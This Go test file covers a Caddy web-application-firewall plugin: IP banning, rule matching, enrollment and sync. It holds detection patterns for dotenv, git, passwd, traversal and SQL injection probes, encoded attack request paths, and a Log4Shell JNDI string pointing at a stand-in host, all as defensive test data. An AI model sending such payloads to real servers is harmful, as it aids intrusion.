package fairway

import (
	"compress/gzip"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/caddyserver/caddy/v2/modules/caddyhttp"
)

func TestValidateCentralURL(t *testing.T) {
	cases := []struct {
		url      string
		insecure bool
		wantErr  bool
	}{
		{"https://fairway.example.com", false, false},
		{"http://127.0.0.1:5000", false, false},
		{"http://10.0.0.5:5000", false, false},
		{"http://172.16.5.10:5000", false, false},
		{"http://192.168.1.50:5000", false, false},
		{"http://100.100.1.5:5000", false, false},
		{"http://[fd00::1]:5000", false, false},
		{"http://localhost:5000", false, false},
		{"http://fairway-central:5000", false, false},
		{"http://8.8.8.8:5000", false, true},
		{"http://fairway.example.com", false, true},
		{"http://fairway.example.com", true, false},
		{"ftp://fairway.example.com", false, true},
	}

	for _, tc := range cases {
		err := ValidateCentralURL(tc.url, tc.insecure)
		if (err != nil) != tc.wantErr {
			t.Errorf("ValidateCentralURL(%q, %v) err=%v, wantErr=%v", tc.url, tc.insecure, err, tc.wantErr)
		}
	}
}

func TestResolveClientIPAntiSpoofing(t *testing.T) {
	state := BuildMatcherState(SyncPayload{
		ETag:           "v1-test",
		TrustedProxies: []string{"173.245.48.0/20", "10.0.0.0/8"},
	})

	// 1. Untrusted peer tries to spoof CF-Connecting-IP and X-Forwarded-For -> MUST be ignored
	r1 := httptest.NewRequest(http.MethodGet, "https://example.com/", nil)
	r1.RemoteAddr = "203.0.113.50:44321"
	r1.Header.Set("CF-Connecting-IP", "1.2.3.4")
	r1.Header.Set("X-Forwarded-For", "1.2.3.4")
	if got := resolveClientIP(r1, state); got != netip.MustParseAddr("203.0.113.50") {
		t.Fatalf("untrusted peer spoofed IP: got %v, want 203.0.113.50", got)
	}

	// 2. Trusted Cloudflare peer with CF-Connecting-IP -> returns CF-Connecting-IP
	r2 := httptest.NewRequest(http.MethodGet, "https://example.com/", nil)
	r2.RemoteAddr = "173.245.48.10:12345"
	r2.Header.Set("CF-Connecting-IP", "198.51.100.77")
	r2.Header.Set("X-Forwarded-For", "9.9.9.9, 173.245.48.10")
	if got := resolveClientIP(r2, state); got != netip.MustParseAddr("198.51.100.77") {
		t.Fatalf("CF-Connecting-IP failed: got %v, want 198.51.100.77", got)
	}

	// 3. Trusted proxy with multi-hop X-Forwarded-For -> right-to-left skipping trusted proxies
	r3 := httptest.NewRequest(http.MethodGet, "https://example.com/", nil)
	r3.RemoteAddr = "10.0.0.5:8080"
	r3.Header.Set("X-Forwarded-For", "8.8.8.8, 198.51.100.42, 173.245.49.1")
	if got := resolveClientIP(r3, state); got != netip.MustParseAddr("198.51.100.42") {
		t.Fatalf("XFF right-to-left failed: got %v, want 198.51.100.42", got)
	}

	// 4. Caddy built-in ClientIPVarKey takes precedence when different from peer
	r4 := httptest.NewRequest(http.MethodGet, "https://example.com/", nil)
	r4.RemoteAddr = "10.0.0.5:8080"
	ctx := context.WithValue(r4.Context(), caddyhttp.VarsCtxKey, map[string]any{
		caddyhttp.ClientIPVarKey: "198.51.100.99",
	})
	r4 = r4.WithContext(ctx)
	if got := resolveClientIP(r4, state); got != netip.MustParseAddr("198.51.100.99") {
		t.Fatalf("Caddy ClientIPVarKey failed: got %v, want 198.51.100.99", got)
	}
}

func TestDoubleEncodedTraversalAndExcludeHosts(t *testing.T) {
	state := BuildMatcherState(SyncPayload{
		ETag: "v1-rules",
		URLRules: []URLRulePayload{
			{
				ID:           "rule_env_probe",
				Name:         "Dotenv Probe",
				Target:       "path",
				MatchType:    "prefix",
				Patterns:     []string{"/.env", "/.git/"},
				ExcludeHosts: []string{"internal.example.com"},
				Action:       "instant_ban",
			},
			{
				ID:        "rule_path_traversal",
				Name:      "Traversal",
				Target:    "path_and_query",
				MatchType: "contains_ci",
				Patterns:  []string{"../", "/etc/passwd"},
				Action:    "instant_ban",
			},
			{
				ID:        "rule_sqli",
				Name:      "SQLi",
				Target:    "query",
				MatchType: "regex",
				Patterns:  []string{`(?i)union\s+select`},
				Action:    "block_and_count",
			},
		},
	})

	// Double-encoded path traversal resolving to /.env: /%252e%252e/%252eenv
	reqDouble := httptest.NewRequest(http.MethodGet, "https://app.example.com/%252e%252e/%252eenv", nil)
	rule, ok := state.MatchURLRule(reqDouble)
	if !ok || rule.ID != "rule_env_probe" {
		t.Fatalf("expected rule_env_probe on double-encoded path, got ok=%v id=%q", ok, rule.ID)
	}

	// Path clean collapse: /foo/../.env
	reqClean := httptest.NewRequest(http.MethodGet, "https://app.example.com/foo/../.env", nil)
	rule, ok = state.MatchURLRule(reqClean)
	if !ok || rule.ID != "rule_env_probe" {
		t.Fatalf("expected rule_env_probe on /foo/../.env, got ok=%v id=%q", ok, rule.ID)
	}

	// Windows-style backslash traversal collapses via cleanURLPath
	reqBackslash := httptest.NewRequest(http.MethodGet, "https://app.example.com/placeholder", nil)
	reqBackslash.URL.Path = `/foo\..\.env`
	reqBackslash.URL.RawPath = `/foo\..\.env`
	rule, ok = state.MatchURLRule(reqBackslash)
	if !ok || rule.ID != "rule_env_probe" {
		t.Fatalf("expected rule_env_probe on backslash traversal, got ok=%v id=%q", ok, rule.ID)
	}

	// IPv6 host normalization strips brackets and optional port
	if got := normalizeHost("[::1]:8443"); got != "::1" {
		t.Fatalf("normalizeHost([::1]:8443) = %q, want ::1", got)
	}
	if got := normalizeHost("[::1]"); got != "::1" {
		t.Fatalf("normalizeHost([::1]) = %q, want ::1", got)
	}

	// Trailing slash preserved for /.git/
	reqGit := httptest.NewRequest(http.MethodGet, "https://app.example.com/.git/config", nil)
	rule, ok = state.MatchURLRule(reqGit)
	if !ok || rule.ID != "rule_env_probe" {
		t.Fatalf("expected rule_env_probe on /.git/config, got ok=%v id=%q", ok, rule.ID)
	}

	// Malformed %ZZ literal does not break decoding of following %2eenv
	reqMalformed := httptest.NewRequest(http.MethodGet, "https://app.example.com/placeholder", nil)
	reqMalformed.URL.Path = "/%ZZ/../.env"
	reqMalformed.URL.RawPath = "/%ZZ/%2e%2e/%2eenv"
	rule, ok = state.MatchURLRule(reqMalformed)
	if !ok {
		t.Fatalf("expected rule match despite malformed %%ZZ literal")
	}

	// exclude_hosts with port stripping and case insensitivity
	reqExcluded := httptest.NewRequest(http.MethodGet, "https://INTERNAL.example.com:8443/.env", nil)
	if r, matched := state.MatchURLRule(reqExcluded); matched {
		t.Fatalf("expected exclude_hosts to skip rule, matched %q", r.ID)
	}

	// Double-encoded query SQLi
	reqSQLi := httptest.NewRequest(http.MethodGet, "https://app.example.com/search?q=1%2520UNION%2520SELECT%25201", nil)
	rule, ok = state.MatchURLRule(reqSQLi)
	if !ok || rule.ID != "rule_sqli" {
		t.Fatalf("expected rule_sqli on double-encoded query, got ok=%v id=%q", ok, rule.ID)
	}
}

func TestMiddlewarePipelineACMEAllowlistAndConcurrentSwap(t *testing.T) {
	app := &App{
		cfg: Config{
			BlockMode:   "html",
			BlockStatus: 403,
		},
		eventsCh: make(chan AccessEvent, eventQueueCapacity),
	}
	initial := BuildMatcherState(SyncPayload{
		ETag:      "v1",
		Allowlist: []string{"192.0.2.10/32"},
		Decisions: DecisionsPayload{
			IPs:   []string{"198.51.100.50"},
			CIDRs: []string{"203.0.113.0/24"},
		},
		URLRules: []URLRulePayload{
			{
				ID:        "rule_env",
				Name:      "Secret Internal Rule Name",
				Target:    "path",
				MatchType: "prefix",
				Patterns:  []string{"/.env"},
				Action:    "instant_ban",
			},
		},
	})
	app.state.Store(initial)

	m := &Middleware{app: app}
	next := caddyhttp.HandlerFunc(func(w http.ResponseWriter, r *http.Request) error {
		w.WriteHeader(http.StatusCreated)
		_, _ = w.Write([]byte("ok"))
		if f, ok := w.(http.Flusher); ok {
			f.Flush()
		}
		return nil
	})

	// 1. Banned IP gets HTML blockpage when Accept: text/html, without leaking rule name
	recHTML := httptest.NewRecorder()
	reqHTML := httptest.NewRequest(http.MethodGet, "https://example.com/", nil)
	reqHTML.RemoteAddr = "198.51.100.50:1234"
	reqHTML.Header.Set("Accept", "text/html,application/xhtml+xml")
	if err := m.ServeHTTP(recHTML, reqHTML, next); err != nil {
		t.Fatal(err)
	}
	if recHTML.Code != 403 || !strings.Contains(recHTML.Header().Get("Content-Type"), "text/html") {
		t.Fatalf("expected 403 HTML blockpage, got %d %s", recHTML.Code, recHTML.Header().Get("Content-Type"))
	}
	if !strings.Contains(recHTML.Body.String(), "fw-") || strings.Contains(recHTML.Body.String(), "Secret Internal Rule Name") {
		t.Fatalf("unexpected blockpage body: %s", recHTML.Body.String())
	}

	// 2. API client gets JSON block response
	recJSON := httptest.NewRecorder()
	reqJSON := httptest.NewRequest(http.MethodGet, "https://example.com/.env", nil)
	reqJSON.RemoteAddr = "198.51.100.77:1234"
	reqJSON.Header.Set("Accept", "application/json")
	if err := m.ServeHTTP(recJSON, reqJSON, next); err != nil {
		t.Fatal(err)
	}
	if recJSON.Code != 403 || !strings.Contains(recJSON.Header().Get("Content-Type"), "application/json") {
		t.Fatalf("expected 403 JSON blockpage, got %d", recJSON.Code)
	}
	var j map[string]string
	if err := json.Unmarshal(recJSON.Body.Bytes(), &j); err != nil || !strings.HasPrefix(j["ref"], "fw-") {
		t.Fatalf("invalid JSON block body: %s", recJSON.Body.String())
	}

	// 3. ACME HTTP-01 challenge ALWAYS bypasses even from banned IP
	recACME := httptest.NewRecorder()
	reqACME := httptest.NewRequest(http.MethodGet, "https://example.com/.well-known/acme-challenge/abc123", nil)
	reqACME.RemoteAddr = "198.51.100.50:1234"
	if err := m.ServeHTTP(recACME, reqACME, next); err != nil {
		t.Fatal(err)
	}
	if recACME.Code != 201 {
		t.Fatalf("ACME challenge was not exempted, got %d", recACME.Code)
	}

	// 4. Allowlisted IP bypasses URL rules too
	recAllow := httptest.NewRecorder()
	reqAllow := httptest.NewRequest(http.MethodGet, "https://example.com/.env", nil)
	reqAllow.RemoteAddr = "192.0.2.10:5555"
	if err := m.ServeHTTP(recAllow, reqAllow, next); err != nil {
		t.Fatal(err)
	}
	if recAllow.Code != 201 {
		t.Fatalf("allowlisted IP should pass, got %d", recAllow.Code)
	}

	// 5. Concurrent atomic.Pointer state swap under parallel requests (-race verification)
	var wg sync.WaitGroup
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			for i := 0; i < 100; i++ {
				if id == 0 && i%10 == 0 {
					app.state.Store(BuildMatcherState(SyncPayload{
						ETag: "v-swap",
						Decisions: DecisionsPayload{
							IPs: []string{"198.51.100.50"},
						},
					}))
				}
				rec := httptest.NewRecorder()
				req := httptest.NewRequest(http.MethodGet, "https://example.com/hello", nil)
				req.RemoteAddr = "198.51.100.99:9000"
				_ = m.ServeHTTP(rec, req, next)
			}
		}(g)
	}
	wg.Wait()
}

func TestEnrollSyncRotateAndFailOpen(t *testing.T) {
	var mode atomic.Int32 // 0=normal, 1=rotate(401), 2=revoked(403)
	var syncCalls atomic.Int32
	var receivedEvents atomic.Int32

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/v1/nodes/enroll":
			w.Header().Set("Content-Type", "application/json")
			key := "sk_node_first"
			if mode.Load() == 1 {
				key = "sk_node_rotated"
			}
			_ = json.NewEncoder(w).Encode(enrollResponse{
				NodeID: "nd_test123",
				APIKey: key,
				Status: "active",
			})
		case "/api/v1/sync":
			syncCalls.Add(1)
			m := mode.Load()
			auth := r.Header.Get("Authorization")
			if m == 1 && auth == "Bearer sk_node_first" {
				w.WriteHeader(http.StatusUnauthorized)
				return
			}
			if m == 2 {
				w.WriteHeader(http.StatusForbidden)
				_, _ = w.Write([]byte(`{"status":"revoked"}`))
				return
			}
			payload := SyncPayload{
				ETag: "v1-mock",
				Decisions: DecisionsPayload{
					IPs: []string{"198.51.100.200"},
				},
			}
			if r.Header.Get("If-None-Match") == `"v1-mock"` {
				w.WriteHeader(http.StatusNotModified)
				return
			}
			w.Header().Set("Content-Encoding", "gzip")
			w.Header().Set("Content-Type", "application/json")
			gz := gzip.NewWriter(w)
			_ = json.NewEncoder(gz).Encode(payload)
			_ = gz.Close()
		case "/api/v1/events":
			var reader io.Reader = r.Body
			if r.Header.Get("Content-Encoding") == "gzip" {
				gz, err := gzip.NewReader(r.Body)
				if err != nil {
					w.WriteHeader(http.StatusBadRequest)
					return
				}
				defer gz.Close()
				reader = gz
			}
			var body struct {
				Events []AccessEvent `json:"events"`
			}
			if err := json.NewDecoder(reader).Decode(&body); err != nil {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			receivedEvents.Add(int32(len(body.Events)))
			w.WriteHeader(http.StatusAccepted)
		}
	}))
	defer srv.Close()

	dataDir := t.TempDir()
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	app := &App{
		cfg: Config{
			CentralURL:        srv.URL,
			EnrollToken:       "enr_test",
			NodeName:          "edge-unit",
			SyncInterval:      50 * time.Millisecond,
			FlushInterval:     50 * time.Millisecond,
			BlockMode:         "html",
			BlockStatus:       403,
			AllowInsecureHTTP: true,
		},
		dataDir:      dataDir,
		caddyVersion: "v2.9.1",
		httpClient:   srv.Client(),
		eventsCh:     make(chan AccessEvent, eventQueueCapacity),
		ctx:          ctx,
		cancel:       cancel,
	}
	app.ensureStarted()

	// Wait for enrollment and initial sync
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		if st := app.state.Load(); st != nil && st.IsBanned(netip.MustParseAddr("198.51.100.200")) {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if st := app.state.Load(); st == nil || !st.IsBanned(netip.MustParseAddr("198.51.100.200")) {
		t.Fatal("expected node to enroll and sync banned IP")
	}

	// Verify credentials file permissions (0600)
	credFile := filepath.Join(dataDir, "fairway", "credentials.json")
	info, err := os.Stat(credFile)
	if err != nil {
		t.Fatalf("credentials.json missing: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("expected 0600 permissions, got %o", info.Mode().Perm())
	}

	// Verify events flush gzipped batch
	app.enqueueEvent(AccessEvent{Ts: time.Now().Unix(), IP: "198.51.100.1", Method: "GET", Path: "/", Status: 200, Action: "allow"})
	deadline = time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && receivedEvents.Load() == 0 {
		time.Sleep(20 * time.Millisecond)
	}
	if receivedEvents.Load() != 1 {
		t.Fatalf("expected 1 flushed event, got %d", receivedEvents.Load())
	}

	// Trigger 401 -> automatic re-enroll with sk_node_rotated
	mode.Store(1)
	deadline = time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		if c := app.getCredentials(); c != nil && c.APIKey == "sk_node_rotated" {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if c := app.getCredentials(); c == nil || c.APIKey != "sk_node_rotated" {
		t.Fatal("expected automatic re-enrollment on 401")
	}

	_ = app.Stop()

	// Verify fail-open when central is unreachable
	appDown := &App{
		cfg: Config{
			CentralURL:        "http://127.0.0.1:1",
			EnrollToken:       "enr_test",
			NodeName:          "edge-offline",
			SyncInterval:      50 * time.Millisecond,
			FlushInterval:     50 * time.Millisecond,
			BlockMode:         "html",
			BlockStatus:       403,
			AllowInsecureHTTP: true,
		},
		dataDir:    t.TempDir(),
		httpClient: &http.Client{Timeout: 100 * time.Millisecond},
		eventsCh:   make(chan AccessEvent, eventQueueCapacity),
	}
	mDown := &Middleware{app: appDown}
	rec := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodGet, "https://example.com/", nil)
	req.RemoteAddr = "198.51.100.200:1234"
	nextOK := caddyhttp.HandlerFunc(func(w http.ResponseWriter, r *http.Request) error {
		w.WriteHeader(http.StatusOK)
		return nil
	})
	if err := mDown.ServeHTTP(rec, req, nextOK); err != nil {
		t.Fatal(err)
	}
	if rec.Code != http.StatusOK {
		t.Fatalf("expected fail-open 200 when central unreachable, got %d", rec.Code)
	}
}

func TestStatusRecorderIgnoresInformational1xx(t *testing.T) {
	inner := httptest.NewRecorder()
	rec := newStatusRecorder(inner)
	rec.WriteHeader(http.StatusEarlyHints)
	rec.WriteHeader(http.StatusNotFound)
	if rec.status != http.StatusNotFound {
		t.Fatalf("expected final status 404 after 103 Early Hints, got %d", rec.status)
	}
}

func TestSyncRestoresDeltasOnServerErrorAndSkipsEventsWhenForbidden(t *testing.T) {
	var syncStatus atomic.Int32
	syncStatus.Store(http.StatusServiceUnavailable)
	var eventCalls atomic.Int32

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/v1/sync":
			w.WriteHeader(int(syncStatus.Load()))
		case "/api/v1/events":
			eventCalls.Add(1)
			w.WriteHeader(http.StatusAccepted)
		}
	}))
	defer srv.Close()

	app := &App{
		cfg: Config{
			CentralURL:        srv.URL,
			NodeName:          "edge-err",
			AllowInsecureHTTP: true,
		},
		httpClient: srv.Client(),
	}
	app.setCredentials(&Credentials{CentralURL: srv.URL, NodeID: "nd_1", NodeName: "edge-err", APIKey: "sk_node_x"})
	app.blockedDelta.Add(3)
	app.requestsDelta.Add(25)

	code, err := app.syncOnce(context.Background())
	if err == nil || code != http.StatusServiceUnavailable {
		t.Fatalf("expected 503 sync error, got code=%d err=%v", code, err)
	}
	if app.blockedDelta.Load() != 3 || app.requestsDelta.Load() != 25 {
		t.Fatalf("expected heartbeat deltas restored after 503, got blocked=%d reqs=%d", app.blockedDelta.Load(), app.requestsDelta.Load())
	}

	// 403 marks nodeBlocked and suppresses /api/v1/events spam
	syncStatus.Store(http.StatusForbidden)
	code, _ = app.syncOnce(context.Background())
	if code != http.StatusForbidden || !app.nodeBlocked.Load() {
		t.Fatalf("expected 403 to set nodeBlocked, code=%d blocked=%v", code, app.nodeBlocked.Load())
	}
	if err := app.postEvents(context.Background(), []AccessEvent{{IP: "198.51.100.1", Method: "GET", Path: "/"}}); err != nil {
		t.Fatalf("unexpected error posting while blocked: %v", err)
	}
	if eventCalls.Load() != 0 {
		t.Fatalf("expected 0 /events HTTP calls while nodeBlocked, got %d", eventCalls.Load())
	}

	// 304 clears nodeBlocked so events resume
	syncStatus.Store(http.StatusNotModified)
	code, err = app.syncOnce(context.Background())
	if err != nil || code != http.StatusNotModified || app.nodeBlocked.Load() {
		t.Fatalf("expected 304 to clear nodeBlocked, code=%d err=%v blocked=%v", code, err, app.nodeBlocked.Load())
	}
	if err := app.postEvents(context.Background(), []AccessEvent{{IP: "198.51.100.1", Method: "GET", Path: "/"}}); err != nil {
		t.Fatalf("expected events post to succeed after unblocked: %v", err)
	}
	if eventCalls.Load() != 1 {
		t.Fatalf("expected 1 /events HTTP call after unblocked, got %d", eventCalls.Load())
	}
}

func TestDiskCachedStateAcrossRestarts(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/v1/sync" {
			payload := SyncPayload{
				ETag: "v9-diskcache",
				Decisions: DecisionsPayload{
					IPs: []string{"198.51.100.201"},
				},
			}
			w.Header().Set("Content-Encoding", "gzip")
			w.Header().Set("Content-Type", "application/json")
			gz := gzip.NewWriter(w)
			_ = json.NewEncoder(gz).Encode(payload)
			_ = gz.Close()
		}
	}))
	defer srv.Close()

	dataDir := t.TempDir()
	app1 := &App{
		cfg: Config{
			CentralURL:        srv.URL,
			NodeName:          "edge-disk",
			AllowInsecureHTTP: true,
		},
		dataDir:    dataDir,
		httpClient: srv.Client(),
	}
	app1.setCredentials(&Credentials{CentralURL: srv.URL, NodeID: "nd_d", NodeName: "edge-disk", APIKey: "sk_node_d"})

	if code, err := app1.syncOnce(context.Background()); err != nil || code != http.StatusOK {
		t.Fatalf("initial sync failed: code=%d err=%v", code, err)
	}

	stateFile := filepath.Join(dataDir, "fairway", "state.json.gz")
	info, err := os.Stat(stateFile)
	if err != nil {
		t.Fatalf("cached state.json.gz missing: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("expected 0600 perms on state.json.gz, got %o", info.Mode().Perm())
	}

	// Simulate restart while central is unreachable: loadCachedState restores protection immediately
	app2 := &App{
		cfg: Config{
			CentralURL:        "http://127.0.0.1:1",
			NodeName:          "edge-disk",
			AllowInsecureHTTP: true,
		},
		dataDir: dataDir,
	}
	if ok := app2.loadCachedState(); !ok {
		t.Fatal("expected loadCachedState to restore persisted policy snapshot")
	}
	st := app2.state.Load()
	if st == nil || st.ETag != "v9-diskcache" || !st.IsBanned(netip.MustParseAddr("198.51.100.201")) {
		t.Fatalf("cached state did not restore ETag and banned IP: %+v", st)
	}
}

func TestLocalInstantBanSelfDefense(t *testing.T) {
	app := &App{
		cfg: Config{
			BlockMode:       "plain",
			BlockStatus:     403,
			LogStaticAssets: true,
		},
		localBans: newLocalBanCache(60 * time.Second),
		eventsCh:  make(chan AccessEvent, eventQueueCapacity),
	}
	app.state.Store(BuildMatcherState(SyncPayload{
		ETag:      "v1-local",
		Allowlist: []string{"192.0.2.5/32"},
		URLRules: []URLRulePayload{
			{
				ID:        "rule_env",
				Target:    "path",
				MatchType: "prefix",
				Patterns:  []string{"/.env"},
				Action:    "instant_ban",
			},
			{
				ID:        "rule_count",
				Target:    "path",
				MatchType: "prefix",
				Patterns:  []string{"/sqli"},
				Action:    "block_and_count",
			},
		},
	}))

	m := &Middleware{app: app}
	nextOK := caddyhttp.HandlerFunc(func(w http.ResponseWriter, r *http.Request) error {
		w.WriteHeader(http.StatusOK)
		return nil
	})

	// 1. Hit instant_ban rule -> blocked AND added to localBans
	rec1 := httptest.NewRecorder()
	req1 := httptest.NewRequest(http.MethodGet, "https://example.com/.env", nil)
	req1.RemoteAddr = "198.51.100.88:4444"
	if err := m.ServeHTTP(rec1, req1, nextOK); err != nil {
		t.Fatal(err)
	}
	if rec1.Code != 403 {
		t.Fatalf("expected 403 on /.env, got %d", rec1.Code)
	}

	// 2. Immediate follow-up request to benign path from same IP is blocked locally without waiting for /sync
	rec2 := httptest.NewRecorder()
	req2 := httptest.NewRequest(http.MethodGet, "https://example.com/index.html", nil)
	req2.RemoteAddr = "198.51.100.88:4445"
	if err := m.ServeHTTP(rec2, req2, nextOK); err != nil {
		t.Fatal(err)
	}
	if rec2.Code != 403 {
		t.Fatalf("expected local instant self-ban 403 on /index.html, got %d", rec2.Code)
	}

	// 3. block_and_count rule does NOT trigger local instant self-ban
	rec3 := httptest.NewRecorder()
	req3 := httptest.NewRequest(http.MethodGet, "https://example.com/sqli", nil)
	req3.RemoteAddr = "198.51.100.89:4446"
	_ = m.ServeHTTP(rec3, req3, nextOK)
	if rec3.Code != 403 {
		t.Fatalf("expected 403 on /sqli, got %d", rec3.Code)
	}
	rec4 := httptest.NewRecorder()
	req4 := httptest.NewRequest(http.MethodGet, "https://example.com/index.html", nil)
	req4.RemoteAddr = "198.51.100.89:4447"
	_ = m.ServeHTTP(rec4, req4, nextOK)
	if rec4.Code != 200 {
		t.Fatalf("block_and_count should not local-ban benign follow-up, got %d", rec4.Code)
	}

	// 4. Expired local ban clears automatically
	ip := netip.MustParseAddr("198.51.100.88")
	if app.localBans.IsBanned(ip, time.Now().Unix()+120) {
		t.Fatal("expected local ban to expire after TTL")
	}
}

func TestStaticAssetTelemetryFilter(t *testing.T) {
	app := &App{
		cfg: Config{
			BlockMode:       "plain",
			BlockStatus:     403,
			LogStaticAssets: false,
		},
		eventsCh: make(chan AccessEvent, eventQueueCapacity),
	}
	m := &Middleware{app: app}

	send := func(urlPath string, status int) {
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodGet, "https://example.com"+urlPath, nil)
		req.RemoteAddr = "198.51.100.12:1234"
		next := caddyhttp.HandlerFunc(func(w http.ResponseWriter, r *http.Request) error {
			w.WriteHeader(status)
			return nil
		})
		if err := m.ServeHTTP(rec, req, next); err != nil {
			t.Fatal(err)
		}
	}

	send("/assets/app.css", http.StatusOK)       // skipped
	send("/assets/logo.PNG", http.StatusOK)      // skipped (case-insensitive)
	send("/assets/missing.css", http.StatusNotFound) // logged (4xx)
	send("/api/v1/items", http.StatusOK)         // logged (non-static)

	if app.requestsDelta.Load() != 4 {
		t.Fatalf("expected all 4 requests counted in requestsDelta, got %d", app.requestsDelta.Load())
	}
	if len(app.eventsCh) != 2 {
		t.Fatalf("expected only 2 non-static/4xx events enqueued, got %d", len(app.eventsCh))
	}
	ev1 := <-app.eventsCh
	ev2 := <-app.eventsCh
	if ev1.Path != "/assets/missing.css" || ev2.Path != "/api/v1/items" {
		t.Fatalf("unexpected logged paths: %q, %q", ev1.Path, ev2.Path)
	}
}

func TestSyncSendsETagAndDroppedEventsHeaders(t *testing.T) {
	var gotETag, gotDropped string
	var failFirst atomic.Bool
	failFirst.Store(true)

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/v1/sync" {
			gotETag = r.Header.Get("X-Fairway-ETag")
			gotDropped = r.Header.Get("X-Fairway-Dropped-Events")
			if failFirst.Swap(false) {
				w.WriteHeader(http.StatusServiceUnavailable)
				return
			}
			w.WriteHeader(http.StatusNotModified)
		}
	}))
	defer srv.Close()

	app := &App{
		cfg: Config{
			CentralURL:        srv.URL,
			NodeName:          "edge-hdr",
			AllowInsecureHTTP: true,
		},
		httpClient: srv.Client(),
	}
	app.setCredentials(&Credentials{CentralURL: srv.URL, NodeID: "nd_h", NodeName: "edge-hdr", APIKey: "sk_node_h"})
	app.state.Store(BuildMatcherState(SyncPayload{ETag: "v7-abc12345"}))
	app.droppedEvents.Add(42)

	// First call fails with 503 -> droppedEvents must be restored
	if code, err := app.syncOnce(context.Background()); err == nil || code != http.StatusServiceUnavailable {
		t.Fatalf("expected 503, got code=%d err=%v", code, err)
	}
	if app.droppedEvents.Load() != 42 {
		t.Fatalf("expected droppedEvents restored to 42 after 503, got %d", app.droppedEvents.Load())
	}

	// Second call succeeds with 304 -> headers reported and counter drained
	if code, err := app.syncOnce(context.Background()); err != nil || code != http.StatusNotModified {
		t.Fatalf("expected 304, got code=%d err=%v", code, err)
	}
	if gotETag != "v7-abc12345" || gotDropped != "42" {
		t.Fatalf("unexpected sync headers: etag=%q dropped=%q", gotETag, gotDropped)
	}
	if app.droppedEvents.Load() != 0 {
		t.Fatalf("expected droppedEvents drained to 0, got %d", app.droppedEvents.Load())
	}
}

func TestURLRuleMethodsWildcardHostsAndHeaderTarget(t *testing.T) {
	state := BuildMatcherState(SyncPayload{
		ETag: "v1-scoped-rules",
		URLRules: []URLRulePayload{
			{
				ID:           "rule_wp_post_only",
				Name:         "WP Login POST Only",
				Target:       "path",
				MatchType:    "exact",
				Patterns:     []string{"/wp-login.php"},
				Methods:      []string{"POST"},
				IncludeHosts: []string{"*.blog.example.com", "main.example.com"},
				ExcludeHosts: []string{"staging.blog.example.com"},
				Action:       "block_and_count",
			},
			{
				ID:         "rule_hdr_jndi",
				Name:       "Referer Log4Shell",
				Target:     "header",
				HeaderName: "referer",
				MatchType:  "contains_ci",
				Patterns:   []string{"${jndi:"},
				Action:     "instant_ban",
			},
		},
	})

	// 1. GET /wp-login.php on included host -> skipped (method mismatch)
	reqGet := httptest.NewRequest(http.MethodGet, "https://eu.blog.example.com/wp-login.php", nil)
	if r, ok := state.MatchURLRule(reqGet); ok {
		t.Fatalf("expected GET to skip POST-only rule, matched %q", r.ID)
	}

	// 2. POST /wp-login.php on wildcard included host -> matches
	reqPostOK := httptest.NewRequest(http.MethodPost, "https://eu.blog.example.com/wp-login.php", nil)
	if r, ok := state.MatchURLRule(reqPostOK); !ok || r.ID != "rule_wp_post_only" {
		t.Fatalf("expected rule_wp_post_only on wildcard host, got ok=%v id=%q", ok, r.ID)
	}

	// 3. POST /wp-login.php on excluded subdomain -> skipped
	reqExcluded := httptest.NewRequest(http.MethodPost, "https://staging.blog.example.com/wp-login.php", nil)
	if r, ok := state.MatchURLRule(reqExcluded); ok {
		t.Fatalf("expected excluded host to skip rule, matched %q", r.ID)
	}

	// 4. POST /wp-login.php on non-included host (and suffix trap evilblog.example.com) -> skipped
	reqOther := httptest.NewRequest(http.MethodPost, "https://evilblog.example.com/wp-login.php", nil)
	if r, ok := state.MatchURLRule(reqOther); ok {
		t.Fatalf("expected non-matching host to skip rule, matched %q", r.ID)
	}

	// 5. Header target matches case-insensitive header name and multi-value headers
	reqHdr := httptest.NewRequest(http.MethodGet, "https://other.example.org/", nil)
	reqHdr.Header.Add("Referer", "https://benign.example.org/")
	reqHdr.Header.Add("Referer", "${JNDI:ldap://evil.example/a}")
	if r, ok := state.MatchURLRule(reqHdr); !ok || r.ID != "rule_hdr_jndi" {
		t.Fatalf("expected rule_hdr_jndi to match Referer header, got ok=%v id=%q", ok, r.ID)
	}
}
